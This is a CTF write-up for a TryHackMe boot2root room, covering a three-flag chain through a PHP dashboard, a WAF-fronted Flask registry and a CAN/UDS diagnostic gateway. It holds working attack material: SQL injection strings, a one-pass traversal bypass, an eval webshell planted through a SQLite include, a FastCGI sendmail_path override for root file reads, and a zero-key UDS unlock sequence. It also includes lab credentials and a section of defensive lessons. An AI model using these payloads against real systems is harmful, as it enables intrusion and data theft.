# TryHackMe — Side Quest 9 — CYPHER CREEK • OPEN ALL NIGHT — “Trouble at Cypher Creek”

> **Private writeup. Not for publication before around New Year.** Flags, credentials and instance identifiers are redacted.


| | |
|---|---|
| **Room** | SQ9: Trouble at Cypher Creek (“Dashing Through the CAN-mas”) |
| **Points / Category / Difficulty** | 120 · Boot2Root · Insane |
| **Final target** | `https://<target-ip>` (hostname `peakboard.internal.corp`) |
| **Exposed services** | `80/tcp` and `443/tcp` — nginx + PHP 8.2.36 (PeakBoard) · `22/tcp` filtered from VPN · loopback-only `127.0.0.1:9292` and `127.0.0.1:9000` (php-fpm) |
| **Completed** | 2026-12-20 (UTC) |
| **Flags** | 3 / 3 |
| **Author** | Spark.Cakes |
| **Series** | Advent of Cyber 2026 — Sidequest 9 |

> The room was re-armed more than once. The final instance used in this writeup was `<target-ip>`; earlier addresses (`<target-ip>`, `<target-ip>`) were retired. The final instance terminated shortly after the packaged framework passed its `foothold` and `flag1` live re-tests, so the remaining framework paths were validated offline and by the original one-off scripts rather than re-run live. That limitation is called out again in **Result and validation status**.

## Table of contents

- [Flags at a glance](#flags-at-a-glance)
- [The story in one paragraph](#the-story-in-one-paragraph)
- [Chain at a glance](#chain-at-a-glance)
- [Tools used](#tools-used)
- [Stage 0 — Recon](#stage-0--recon-finding-the-front-desk)
- [Stage 1 — PeakBoard](#stage-1--peakboard-stored-php-fastcgi-and-flag-1)
- [Stage 2 — Fleet Registry](#stage-2--fleet-registry-waf-body-bypass-and-flag-2)
- [Stage 3 — CAN/UDS](#stage-3--canuds-flag-3)
- [Dead ends and counterevidence](#dead-ends-and-counterevidence)
- [Root causes and defensive lessons](#root-causes-and-defensive-lessons)
- [Result and validation status](#result-and-validation-status)
- [Timeline](#timeline)
- [Appendix A — reusable request snippets](#appendix-a--reusable-request-snippets)
- [Appendix B — packaged framework](#appendix-b--packaged-framework)
- [References and artifacts](#references-and-artifacts)

---
## Flags at a glance

| # | Flag | Where it lived |
|---|---|---|
| 1 | `THM{████…}` | Root-only `/flag.txt`, read through SUID `/readflag` executed via php-fpm `PHP_ADMIN_VALUE` / `sendmail_path` |
| 2 | `THM{████…}` | Fleet Registry diagnostics SQLite table `waf_bypass_flags.flag` (`note=stage2-completion`), via a JSON-body UNION SQL injection |
| 3 | `THM{████…}` | UDS `ReadMemoryByAddress` (`23 44`) at address `0x2000` on the CAN diagnostic gateway (`0x7E7`) |

**Evidence caveat:** Flag 1 has a live framework output capture, and Flag 3 has a raw UDS memory dump. Flag 2's exact request and observed result are preserved in the session transcript and in `evidence/flag2_transcript_excerpt.txt`, but the raw HTTP response body was not saved to disk before the target disappeared. This file does not present a reconstructed response as a raw capture.

## The story in one paragraph

PeakBoard is a PHP dashboard with an injectable login query, a one-pass `str_replace('../', '', ...)` traversal filter, and an `export.php` template include that uses only `file_exists()`. The login SQL injection opens the dashboard; the traversal leaks the source and `CHANGELOG.md`, which reveals that PHP execution is disabled under `/uploads`. A support ticket stores an unvalidated `priority` value in SQLite, and pointing `export.php` at `peakboard.db` makes PHP execute the stored `<?php ... ?>` payload. The resulting shell writes a small FastCGI client for `127.0.0.1:9000`; setting `PHP_ADMIN_VALUE` gives `open_basedir=/` and `sendmail_path=/readflag > /tmp/pb_cache/cc9_flag1.out`, so `mail()` runs the SUID reader and returns Flag 1. The same primitive reads `/entrypoint.sh`, which contains the root password, and a pty-based `su` helper turns that into root command execution. Root lets the container add the management VLAN route `10.10.20.0/24 via 10.10.10.2 dev eth0`. Reversing the root Go daemon `pb-fleet-syncd` reveals the Fleet Registry URL `http://10.10.10.2:8080`, the `svc_waf` credentials, and a timestamped `X-Internal-Token` scheme. The Fleet Registry is a Flask app behind a WAF that blocks crafted query-string payloads but does not inspect JSON request bodies; a UNION injection in `POST /api/diagnostics` dumps `waf_bypass_flags` (Flag 2), the internal service inventory, and the network zones. The inventory points to `ccmo-canbus-diag` at `10.10.20.3:29536`, which speaks raw 12-byte CAN-over-TCP frames (4-byte big-endian arbitration ID + 8 bytes of data). Using request ID `0x7E7` and response ID `0x7EF`, we open an extended UDS session (`10 03`), climb the `27` security ladder through `3F` with zero-filled four-byte keys, and issue `ReadMemoryByAddress` (`23 44 00 00 20 00 00 00 00 40`) to read Flag 3 at `0x2000`. The gateway allows roughly 29 request frames per TCP connection before returning `NRC 0x21`; reconnecting resets the frame budget while keeping the UDS session and security state.

## Chain at a glance

```text
https://<target-ip>  (PeakBoard / nginx / PHP 8.2.36)
  │  POST /login.php                 username=' OR 1=1 -- -
  │  GET  /documents.php?download=....//...   one-pass traversal → source
  ▼
POST /tickets.php  priority=<?php ... ?>  → stored in data/peakboard.db
  │  GET /export.php?template=../../data/peakboard.db
  ▼
Stored PHP executes inside the export include → uploads/cc_bridge.php
  │  direct /uploads/*.php is 403; invoke the bridge via export.php?template=../../uploads/cc_bridge.php
  ▼
FastCGI client → 127.0.0.1:9000 with PHP_ADMIN_VALUE
  ├─ open_basedir=/ ; sendmail_path=/readflag > /tmp/pb_cache/cc9_flag1.out
  │    → mail() → /readflag → /flag.txt → FLAG 1
  ├─ /entrypoint.sh root password → pty su helper → root
  └─ ip route replace 10.10.20.0/24 via 10.10.10.2 dev eth0
  ▼
http://10.10.10.2:8080  (Creek Fleet Registry — Flask + WAF)
  │  login as svc_waf → Flask session {role: operator, uid: 1}
  │  WAF blocks crafted query-string payloads; JSON body is not inspected
  │  POST /api/diagnostics  {"service":"' UNION SELECT ... FROM waf_bypass_flags -- "}
  │    → FLAG 2
  │  internal_services → ccmo-canbus-diag 10.10.20.3:29536
  ▼
CAN-over-TCP 10.10.20.3:29536  (12-byte frames: 4B arb ID BE + 8B data)
  │  request 0x7E7 → response 0x7EF; ~29 request frames per TCP connection
  │  11 01 → 10 03 → 27 01/02 ... 27 3F/40 (zero keys accepted)
  │  23 44 00 00 20 00 00 00 00 40
  ▼
0x2000: THM{████…} → FLAG 3
```

## Tools used

- `nmap`/manual HTTPS probing for the initial service picture.
- `curl`, Python `requests`, and small PHP probes for PeakBoard and the Fleet Registry.
- PHP source review, `php -l`, and a raw FastCGI client written in PHP to reach `127.0.0.1:9000`.
- SQLite inspection and `sqlite3`-style UNION queries against the Fleet diagnostics API.
- `strings`, `objdump`, and Python slices for the Go binary `/usr/local/sbin/pb-fleet-syncd`.
- Python raw sockets and an ISO-TP/UDS helper for the CAN-over-TCP bus.
- The consolidated `cc9.py` framework and the offline test suite in this package.

---

## Stage 0 — Recon: finding the front desk

The externally reachable surface was small:

- `80/tcp` and `443/tcp` served the PeakBoard PHP application; PHP reported `PHP/8.2.36`.
- SSH was filtered from the VPN.
- `127.0.0.1:9292` and `127.0.0.1:9000` were loopback-only inside the PeakBoard container. The `9000` service was php-fpm and became important later; the `9292` internal API was explored but was not needed for the final chain.
- The TLS certificate/hostname pointed to `peakboard.internal.corp`.

`robots.txt` and directory brute-force results exposed the application layout, including `/CHANGELOG.md`, `/uploads/`, `/data/`, `/includes/`, and `/templates/`. `/CHANGELOG.md` contained the crucial operational note that PHP execution had been disabled for the upload directory. Direct requests to `/uploads/*.php` later confirmed the `403` behavior.

The first useful bug was in `documents.php`:

```php
$file = $_GET['download'] ?? '';
$file = str_replace('../', '', $file);          // single pass
$path = __DIR__ . '/uploads/' . $file;
```

Because the replacement is not recursive, `....//` becomes `../` after one pass. For example:

```http
GET /documents.php?download=....//includes/auth.php HTTP/1.1
```

reads outside `/uploads` while still satisfying the naive filter. This was used to retrieve `login.php`, `tickets.php`, `export.php`, `includes/*.php`, `CHANGELOG.md`, and later the SQLite database.

## Stage 1 — PeakBoard: stored PHP, FastCGI, and Flag 1

### 1.1 Login and source review

The login form was injectable:

```http
POST /login.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=' OR 1=1 -- -&password=x
```

That returned a valid session and redirected to the dashboard. With the source tree in hand, three pieces lined up:

1. **`tickets.php` stored the `priority` field without validation.** The insert used a prepared statement, so this was not SQL injection; the problem was that the raw value was stored in SQLite and later included as PHP.
2. **`export.php` included a template selected by the user.** The relevant logic was equivalent to:

   ```php
   $sanitizedTemplate = str_replace('../', '', $_GET['template'] ?? '');
   $validatedReportPath = __DIR__ . '/templates/reports/' . $sanitizedTemplate;
   if (file_exists($validatedReportPath)) {
       include($validatedReportPath);
   }
   ```

   `file_exists()` followed the `../../` segments, and there was no `realpath()` containment check, extension check, or allowlist.
3. **PHP execution was disabled in `/uploads` by nginx, but not by PHP's `include`.** A direct request to `/uploads/cc_bridge.php` returned `403`; including that same file through `export.php` executed it normally.

### 1.2 Ticket → SQLite → `include`

A support ticket was created with a PHP payload in `priority`, for example:

```php
<?php
file_put_contents(
    '/var/www/html/uploads/cc_bridge.php',
    base64_decode('PD9waHAgZWNobyAiQ0M5X09CX09LIjsgPz4=')
);
?>
```

Requesting `export.php?template=../../data/peakboard.db` made the PHP interpreter walk the SQLite file. The literal `<?php ... ?>` bytes stored in the ticket row were treated as code and the bridge file was written. Because `/uploads/*.php` was blocked by nginx, the shell was invoked through the include sink instead:

```http
POST /export.php?template=../../uploads/cc_bridge.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

e=<php code>
```

The bridge is a minimal `eval($_REQUEST['e'])` wrapper and runs as `www-data`.

### 1.3 FastCGI and the `sendmail_path` trick

The bridge alone could not read `/flag.txt`; that file was owned by root. The next step was to upload two small PHP files into `/uploads`:

- `cc_fcgi.php` — a raw FastCGI client that connects to `127.0.0.1:9000` and speaks `BEGIN_REQUEST` + `PARAMS`.
- `cc_runner.php` — a runner that `eval()`s a task file.

The FastCGI client passed `PHP_ADMIN_VALUE` on the request. Two values were decisive:

```text
open_basedir=/
sendmail_path=/readflag > /tmp/pb_cache/cc9_flag1.out
```

The `open_basedir=/` override lifted the normal PHP directory restriction for that request. With `sendmail_path` pointed at the SUID `/readflag` binary, a normal `mail(...)` call caused PHP to execute:

```text
/readflag > /tmp/pb_cache/cc9_flag1.out
```

The output file was then read through the same FastCGI route. `/flag.txt` was mode `100400` and root-owned, and `/readflag` was a root-owned SUID binary (`104755`); both were enumerated in the earlier root-context file listing.

**Flag 1:**

```text
THM{████…}
```

Live framework output captured at `02:10:27 UTC` on 2026-12-20 is in `evidence/cc9_flag1_test.txt`.

### 1.4 Root from `/entrypoint.sh`

With FastCGI file read available, `/entrypoint.sh` was readable. Its opening lines contained:

```bash
# Set root password (same as fleet-sync service account for privilege escalation path)
echo "root:Nx_W@F_Acc3ss!_8832" | chpasswd
```

The packaged framework rediscovers this line automatically with a regex instead of hard-coding the password in the script body.

To use it without an interactive TTY, the framework uploads a small Python helper that:

1. forks a pty;
2. executes `/bin/su -c "<command>" root`;
3. waits for the `Password` prompt;
4. writes the recovered password;
5. captures stdout/stderr and exits.

The helper is launched by setting `sendmail_path` to `/usr/bin/python3 /var/www/html/uploads/cc9_su.py` and triggering `mail()`. The captured output in `evidence/root_fsgrep.txt` ends with `status=0 sent=True` and includes root-only paths, `/flag.txt`, `/readflag`, `/entrypoint.sh`, and the root action. With root command execution, the path to the management network was set or reasserted:

```bash
ip route replace 10.10.20.0/24 via 10.10.10.2 dev eth0
```

A scan from inside the container then showed `10.10.20.3:29536` open (`evidence/pscan20.txt`).

## Stage 2 — Fleet Registry: WAF body bypass and Flag 2

### 2.1 Credentials and endpoint

`/usr/local/sbin/pb-fleet-syncd` is a root-owned Go sync daemon. Static inspection of the binary and its embedded data revealed:

- Fleet Registry base URL: `http://10.10.10.2:8080` (the working scheme was HTTP, not HTTPS)
- service account: `svc_waf`
- password: `Nx_W@F_Acc3ss!_8832` (the same value as the container's root password)
- a credential JSON template with `{"username":"%s","password":"%s","source":"peakboard"}`
- an internal health path `/api/v1/healthcheck` and an `X-Internal-Token: nhsa-<timestamp>` header scheme

The internal token endpoint on ports 80/443 was not reachable in testing and was not needed for the final path. The important result was that the Fleet Registry at port `8080` was reachable from inside the PeakBoard container.

### 2.2 Login and WAF behavior

Login used a normal form POST:

```http
POST /login HTTP/1.1
Host: 10.10.10.2:8080
Content-Type: application/x-www-form-urlencoded

username=svc_waf&password=Nx_W@F_Acc3ss!_8832
```

The response landed on `http://10.10.10.2:8080/dashboard` as the operator account. The session cookie payload decoded to:

```json
{"role":"operator","uid":1,"user":"svc_waf"}
```

The app titled itself **Creek Fleet Registry**. Crafted SQL payloads in query strings were rejected by the WAF:

```http
HTTP/1.1 403 Forbidden
X-Waf-Block: ...

{"error":"Request blocked by WAF","code":"WAF_DENY"}
```

However, the same API endpoints accepted parameters in a JSON body and the body values reached SQLite without the WAF blocking them. This is a coverage gap rather than a cryptographic bypass: query-string inspection did not extend to JSON POST bodies. Simple quote probes also returned empty result sets rather than data, while the crafted UNION payload in the JSON body succeeded.

### 2.3 JSON-body SQL injection → Flag 2

The diagnostics endpoint accepted:

```http
POST /api/diagnostics HTTP/1.1
Host: 10.10.10.2:8080
Content-Type: application/json
Cookie: session=<operator session>

{"service":"' UNION SELECT id, flag, note, 0, '', '' FROM waf_bypass_flags -- "}
```

The query's six output columns mapped onto the diagnostics row shape (`id`, `service_name`, `endpoint`, `port`, `auth_token`, `description`). The returned row had the flag in `service_name`:

```text
THM{████…}
```

The accompanying note value was `stage2-completion`.

**Flag 2:**

```text
THM{████…}
```

The exact request and transcript-derived observation are recorded in `evidence/flag2_transcript_excerpt.txt`. A separate raw HTTP response capture was not retained on disk; this is the one evidence gap in the chain.

### 2.4 What the diagnostics database exposed

The same UNION technique against `internal_services` enumerated the internal fleet services:

| Service | Endpoint | Auth token | Description |
|---|---|---|---|
| `ccmo-canbus-diag` | `10.10.20.3:29536` | `diag_key_7f3a9b2e` | CAN-over-TCP diagnostic bus — 12-byte raw frames (4B arb_id BE + 8B data) |
| `log-aggregator` | `10.10.10.4:5514` | `log_key_ae91c4d2` | Central syslog collector — UDP/TCP |
| `config-store` | `10.10.10.5:8500` | `cfg_key_bb12f8e1` | Service configuration registry — HTTP API |
| `firmware-repo` | `10.10.10.5:8443` | `fw_key_d4e2f103` | Firmware binary repository — HTTPS pull only |

The `network_zones` table gave the segmentation picture:

| Zone | CIDR | VLAN |
|---|---|---|
| diagnostic-bus | `10.10.10.0/24` | 100 |
| management | `10.10.20.0/24` | 200 |
| telemetry | `10.10.30.0/24` | 300 |
| firmware-update | `10.10.40.0/24` | 400 |

The other internal hosts (`10.10.10.4`, `10.10.10.5`, `10.10.10.6`) were not reachable from the PeakBoard container using the available paths, and their credentials were not needed. The CAN diagnostic service on `10.10.20.3:29536` was the live next hop.

## Stage 3 — CAN/UDS: Flag 3

### 3.1 Routing and transport

From the PeakBoard root context, the management VLAN route was set:

```bash
ip route replace 10.10.20.0/24 via 10.10.10.2 dev eth0
```

A port scan inside the container then showed `10.10.20.3:29536` open. The service was reachable with a raw TCP socket; no HTTP handshake or auth token exchange was required. The service description in the Fleet database is the protocol specification:

```text
12-byte raw frames
  4 bytes: arbitration ID, big-endian
  8 bytes: CAN data payload
```

For the diagnostic gateway, requests were sent to arbitration ID `0x7E7` and responses arrived from `0x7EF`. The 8-byte payload behaved like ISO-TP/UDS:

- single frame: `0x0L <L bytes> <padding>`
- first frame: `0x1H 0xLL <6 bytes>`
- flow control: `0x30 0x00 0x00 0x00 0x00 0x00 0x00 0x00`
- consecutive frame: `0x2N <7 bytes>`
- negative response: `0x7F <service> <NRC>`

Every new TCP connection had a budget of roughly 29 request frames. Once the budget was exhausted, the gateway answered with `NRC 0x21` (`busyRepeatRequest`). Closing and reconnecting reset the frame budget, but the UDS session and security state persisted at the gateway. The UDS helper (`cc_uds_lib.py` / the copy embedded in `cc9.py`) therefore keeps a frame counter and reconnects before sending a request that would cross `LIMIT = 29`.

### 3.2 Session and the security ladder

The working sequence was:

1. `11 01` — `ECUReset` hard reset.
2. Wait for the gateway to come back.
3. `10 03` — `DiagnosticSessionControl` extended session.
4. For every odd subfunction from `01` through `3F`:
   - `27 <odd>` — `SecurityAccess` request seed;
   - `27 <even> 00 00 00 00` — send a four-byte key.

The seed was returned as `67 <odd> <4-byte seed>`. At every level we tried, the zero-filled key `00 00 00 00` was accepted (`67 <even>`), so no token-derived key or seed algorithm was needed. The levels had to be traversed in ascending order; an out-of-order `27` request resulted in `NRC 0x24` (`requestSequenceError`).

Stopping at level `0x07` was not enough: `ReadMemoryByAddress` at `0x1000` was still gated or only exposed a header, and the memory dump did not contain the flag. Ascending through the full ladder to `0x3F`/`0x40` unlocked the read service. The raw capture starts its successful pass with:

```text
unlocked through 3F
```

### 3.3 ReadMemoryByAddress → Flag 3

With the gateway fully unlocked, service `0x23` (`ReadMemoryByAddress`) described the memory layout:

- `0x1000` → ASCII `CC_CFG` followed by padding (configuration block)
- `0x2000` → the flag
- `0x3000` → random bytes

The request used ALFID `0x44` (four-byte address, four-byte size):

```text
UDS payload: 23 44 00 00 20 00 00 00 00 40
             │  │  └──────┬─────┘ └───┬───┘
             │  │       address     size = 0x40
             │  └ ALFID 0x44 (4-byte address)
             └ service 0x23 ReadMemoryByAddress
```

The response was `0x63` followed by the memory contents. Read at `0x2000`:

```text
hex: 54484d7b643134675f6d3064756c335f70776e33645f673474337734797d...
txt: THM{████…}
```

**Flag 3:**

```text
THM{████…}
```

The raw capture (`unlocked through 3F`, the `0x1000` config block, both `0x2000` reads, and the `0x3000` random block) is in `evidence/can_flag3.txt`.

---

## Dead ends and counterevidence

These were tested and did not form part of the final chain:

- **Direct `/uploads/*.php`**: returned `403` because nginx disabled PHP execution in the upload directory. The bypass was to include the uploaded file through `export.php`, not to request it directly.
- **A single `../` in `documents.php`**: the `str_replace('../', '', ...)` filter stripped it, so the traversal needed the one-pass double form (`....//`).
- **Fleet query-string SQL injection**: crafted payloads were blocked by the WAF or returned empty results. The working path was the JSON body on the same API endpoints.
- **Fleet admin password cracking / Flask session forgery / POP chains**: not required. The operator account `svc_waf` was sufficient for the diagnostics UNION injection.
- **Internal Fleet health endpoint on ports 80/443**: unreachable/refused in testing; the `X-Internal-Token` scheme was recovered from `pb-fleet-syncd` but was not needed.
- **Other internal services**: `10.10.10.4`, `10.10.10.5`, and `10.10.10.6` were unreachable from the PeakBoard container or returned timeouts/no route. Their tokens were enumerated but unused.
- **CAN token/seed derivation**: `diag_key_7f3a9b2e` was recovered, but the raw gateway did not require the token and accepted the zero key at every security level.
- **Stopping the UDS unlock at `0x07`**: did not expose the flag. The full ladder to `0x3F` was required.
- **Three-byte-address ALFID and out-of-order security requests**: produced negative responses (`NRC 0x31`/`0x24`); the working form was four-byte ALFID `0x44` after ascending the ladder in order.
- **Other ECUs**: the diagnostic gateway at `0x7E7` was the only ECU needed for the final memory read. Other arbitration IDs were explored for additional context but were not required.

## Root causes and defensive lessons

1. **SQL injection in the login form.** Parameterized queries and a central authentication helper are required; a WAF cannot repair a query built by string concatenation.
2. **Single-pass traversal filtering.** `str_replace('../', '', $input)` is not a sanitizer. Resolve the final path with `realpath()` and enforce containment inside an allowed directory; reject anything outside an explicit allowlist.
3. **Arbitrary template include guarded only by `file_exists()`.** The include path needed an allowlist of report templates, a realpath containment check, and an extension constraint. A `.db` file should never be includable as PHP.
4. **Stored PHP executed through an include sink.** Disabling PHP in `/uploads` reduced direct execution but did not remove the dangerous include primitive. User-controlled data must never be stored in a location that an include can reach, and uploads should be stored outside the web root with normalized names.
5. **FastCGI `PHP_ADMIN_VALUE` from web-facing PHP.** The bridge could override `open_basedir` and `sendmail_path` for the php-fpm pool. The pool should reject client-supplied `PHP_ADMIN_VALUE`, run with a restrictive `open_basedir`, and disallow dangerous `sendmail_path` overrides.
6. **SUID `/readflag` plus command execution in `sendmail_path`.** The SUID binary was effectively an arbitrary root-file read primitive once the attacker controlled `sendmail_path`. Avoid shipping a SUID reader for a flag file; serve the secret through a narrowly scoped privileged service rather than a general root helper.
7. **Root password in `/entrypoint.sh` reused as a service password.** Secrets in shell scripts and binaries are recoverable by any file-read primitive. The same value also appeared in `pb-fleet-syncd`, creating a direct path from web RCE to Fleet Registry. Secrets must be injected at runtime, scoped per service, and rotated.
8. **WAF inspection gap for JSON bodies.** The WAF checked query strings but not JSON POST fields. The fix is prepared statements in the Flask/SQLite data layer, with WAF coverage for every input channel as defense in depth.
9. **Flat internal trust and a routable management VLAN.** The compromised container only needed a route to reach the management network. The CAN diagnostic service accepted raw frames without enforcing its advertised auth token. Network policy, service authentication, and segmentation should not depend on the absence of a route.
10. **Weak UDS security access.** The gateway accepted a zero key at every level and exposed secret memory through `ReadMemoryByAddress`. Security access should use real seed/key derivation, restrict sensitive memory ranges, and rate-limit or lock out repeated `27` sequences.

## Result and validation status

| Check | Result |
|---|---|
| Flag 1 | Confirmed: `THM{████…}`; live framework capture in `evidence/cc9_flag1_test.txt` |
| Flag 2 | Confirmed: `THM{████…}`; exact request/result recorded in transcript; raw HTTP response body not retained |
| Flag 3 | Confirmed: `THM{████…}`; raw UDS memory dump in `evidence/can_flag3.txt` |
| Packaged framework `foothold` | Live re-test passed at `02:10:20 UTC` on the final target |
| Packaged framework `flag1` | Live re-test passed at `02:10:27 UTC` on the final target |
| Packaged framework `root` / Fleet / `flag3` | Offline checks pass; live re-test was not possible because the instance terminated at about `02:11 UTC` |
| Offline suite | `ALL OFFLINE CHECKS PASSED` (`evidence/offline_checks.txt`) |

The final instance is dead, and no further target interaction was attempted after the connection refused. The framework's `root`, Fleet, and CAN paths are based on the same working primitives verified by the one-off scripts during the original solve, but they are not claimed as freshly live-tested in the packaged form.

## Timeline

| When | Event |
|---|---|
| 2026-12-19 | Initial PeakBoard chain: login SQLi, source traversal, stored PHP in SQLite, FastCGI bridge, Flag 1, root password/root helper |
| 2026-12-19 | Fleet Registry credentials from `pb-fleet-syncd`, JSON-body UNION SQL injection, Flag 2, service and zone enumeration |
| 2026-12-20 ~02:00 UTC | Full UDS unlock to `0x3F` and `ReadMemoryByAddress` at `0x2000`; Flag 3 captured |
| 2026-12-20 02:10:20 UTC | Packaged `cc9.py foothold` live re-test passed |
| 2026-12-20 02:10:27 UTC | Packaged `cc9.py flag1` live re-test passed |
| 2026-12-20 ~02:11 UTC | Final instance stopped responding; subsequent framework live tests failed with connection refused |
| 2026-12-20 afterward | Offline validation, writeup, evidence bundle, and zip packaging completed locally on ParrotOS |

## Appendix A — reusable request snippets

### A.1 PeakBoard

```http
POST /login.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=' OR 1=1 -- -&password=x
```

```http
GET /documents.php?download=....//includes/auth.php HTTP/1.1
```

```php
<?php
// Stored in tickets.priority, executed when peakboard.db is included.
file_put_contents('/var/www/html/uploads/cc_bridge.php', base64_decode('...'));
?>
```

```http
GET /export.php?template=../../data/peakboard.db HTTP/1.1
```

Once the bridge exists, invoke it through the include sink rather than directly:

```http
POST /export.php?template=../../uploads/cc_bridge.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

e=<code>
```

### A.2 Fleet Registry

```http
POST /login HTTP/1.1
Host: 10.10.10.2:8080
Content-Type: application/x-www-form-urlencoded

username=svc_waf&password=Nx_W@F_Acc3ss!_8832
```

```http
POST /api/diagnostics HTTP/1.1
Host: 10.10.10.2:8080
Content-Type: application/json
Cookie: session=<operator session>

{"service":"' UNION SELECT id, flag, note, 0, '', '' FROM waf_bypass_flags -- "}
```

### A.3 CAN/UDS

```text
TCP frame = 4-byte big-endian arbitration ID || 8-byte data
request ID  = 0x7E7
response ID = 0x7EF
```

```text
11 01                                  # ECUReset hard reset
10 03                                  # extended diagnostic session
27 01                                   # request seed, level 1
27 02 00 00 00 00                      # zero key accepted
...                                     # repeat odd/even pairs through 3F/40
23 44 00 00 20 00 00 00 00 40          # ReadMemoryByAddress, address 0x2000, size 0x40
```

## Appendix B — packaged framework

`cc9.py` consolidates the one-off scripts into one CLI:

```bash
python3 cc9.py --target https://<MACHINE_IP> foothold
python3 cc9.py --target https://<MACHINE_IP> flag1
python3 cc9.py --target https://<MACHINE_IP> root --cmd "id"
python3 cc9.py --target https://<MACHINE_IP> fleet-recon
python3 cc9.py --target https://<MACHINE_IP> flag2
python3 cc9.py --target https://<MACHINE_IP> flag3
# or run the full chain:
python3 cc9.py --target https://<MACHINE_IP> all
```

The default target is the retired instance from this run and must be overridden for a new instance. The default Fleet URL is `http://10.10.10.2:8080`. See `README.md` for prerequisites, subcommands, and validation notes.

## References and artifacts

- `cc9.py` — consolidated framework (PeakBoard → FastCGI → root → Fleet → CAN/UDS).
- `tests/test_offline.py` — compile, PHP lint, parser, root-password, and stage-marker checks.
- `evidence/cc9_foothold_test.txt` — live framework `foothold` output.
- `evidence/cc9_flag1_test.txt` — live framework `flag1` output.
- `evidence/fleet_recon.txt`, `evidence/fleet_sqli.txt`, `evidence/devices2.txt` — Fleet Registry recon and diagnostics data.
- `evidence/flag2_transcript_excerpt.txt` — exact Flag 2 request/observed result; not a raw HTTP capture.
- `evidence/can_flag3.txt` — raw UDS memory-read output.
- `evidence/root_fsgrep.txt` — root helper output and root-only file listing.
- `evidence/root_entrypoint_excerpt.txt` — transcript-derived excerpt of the observed root password line in `/entrypoint.sh`.
- `evidence/root_routes.txt` — route and neighbor context around the management VLAN route.
- `evidence/pscan20.txt` — management-network port scan showing `10.10.20.3:29536`.
- `evidence/syncd_strings_excerpt.txt` — strings excerpt from `pb-fleet-syncd` showing the internal token/healthcheck markers.
- `evidence/offline_checks.txt` — result of running the offline test suite.
- `reference/` — the as-solved one-off scripts retained for audit and comparison.

---

**Series navigation:** [← SQ8: The Stream](https://github.com/its-sparky/SQ8-AoC-2026-The-Stream_writeup) · [SQ10: The Scaling of Mt. Ransummit →](https://github.com/its-sparky/SQ10-AoC-2026-The-Scaling-of-Mt-Ransummit_writeup)
